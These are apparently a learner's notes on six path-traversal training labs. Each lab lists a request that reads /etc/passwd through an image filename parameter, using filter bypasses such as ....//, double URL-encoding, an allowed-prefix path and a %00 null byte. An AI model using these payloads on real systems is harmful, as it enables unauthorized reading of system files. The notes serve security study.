# Path traversal

## Lab 1.  File path traversal, simple case
1. For `GET /image?filename=20.jpg`
2. Modify `GET /image?filename=../../../etc/passwd`
   

## Lab 2. File path traversal, traversal sequences blocked with absolute path bypass
- Do `GET /image?filename=/etc/passwd`

## Lab 3. File path traversal, traversal sequences stripped non-recursively
- Do `GET /image?filename=....//....//....//etc/passwd`
![alt text](image.png)
## Lab 4. File path traversal, traversal sequences stripped with superfluous URL-decode
- Do `GET /image?filename=..%252f..%252f..%252fetc/passwd`
- Which is the double encoded
  - Double encoded `..%252f..%252f..%252fetc/passwd`  
  - Single encoded `..%2f..%2f..%2fetc/passwd`
  - Original string `../../../etc/passwd`

## Lab 5. File path traversal, validation of start of path
1. For `GET /image?filename=/var/www/images/61.jpg`
2. Modify `GET /image?filename=/var/www/images/../../../etc/passwd`

## Lab 6. File path traversal, validation of file extension with null byte bypass
- Do `GET /image?filename=../../../etc/passwd%00.png` where it validates that `.png` has to be passed and `%00` is just null